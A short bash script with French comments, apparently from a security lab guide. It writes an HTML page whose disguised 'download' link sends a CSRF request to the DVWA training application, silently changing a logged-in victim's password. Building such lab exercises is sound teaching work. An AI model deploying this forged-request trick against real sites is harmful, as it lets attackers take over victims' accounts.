#!/usr/bin/env bash
# Guide § 7 (attaque 3) — page HTML contenant le lien CSRF piégé.
# Remplacer <IP_VM> par l'adresse de la VM DVWA via DVWA_BASE_URL.
set -euo pipefail

: "${DVWA_BASE_URL:?Definir DVWA_BASE_URL (ex. http://192.168.50.20)}"

DEST=/var/www/html/trap/index.html
sudo mkdir -p /var/www/html/trap
sudo tee "${DEST}" >/dev/null <<HTML
<!DOCTYPE html>
<html lang="en">
 <body>
  <h3>Télécharger le fichier</h3>
  <a href="${DVWA_BASE_URL}/DVWA/vulnerabilities/csrf/?password_new=12345&password_conf=12345&Change=Change#">
   Cliquer ici
  </a>
 </body>
</html>
HTML

echo "Page piégée écrite dans ${DEST}"
echo "Elle doit être ouverte par une victime déjà connectée à DVWA (session active)."
